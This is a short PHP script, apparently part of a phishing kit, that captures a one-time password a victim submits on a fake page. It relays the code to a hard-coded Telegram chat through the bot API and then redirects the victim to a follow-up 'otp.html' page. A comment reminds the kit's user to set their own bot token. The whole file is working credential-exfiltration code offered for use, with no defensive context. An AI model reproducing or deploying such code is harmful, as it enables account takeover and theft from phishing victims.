<?php
$message .= "OTP   : ".$_POST['email']."\n";


// IMPORTANT VARIABLE MUST BE CHANGED FOR TELEGRAM


$token = "#";
    file_get_contents("https://api.telegram.org/bot$token/sendMessage?chat_id=7378155762&text=" . urlencode($message)."" );

header("Location: otp.html");

?>
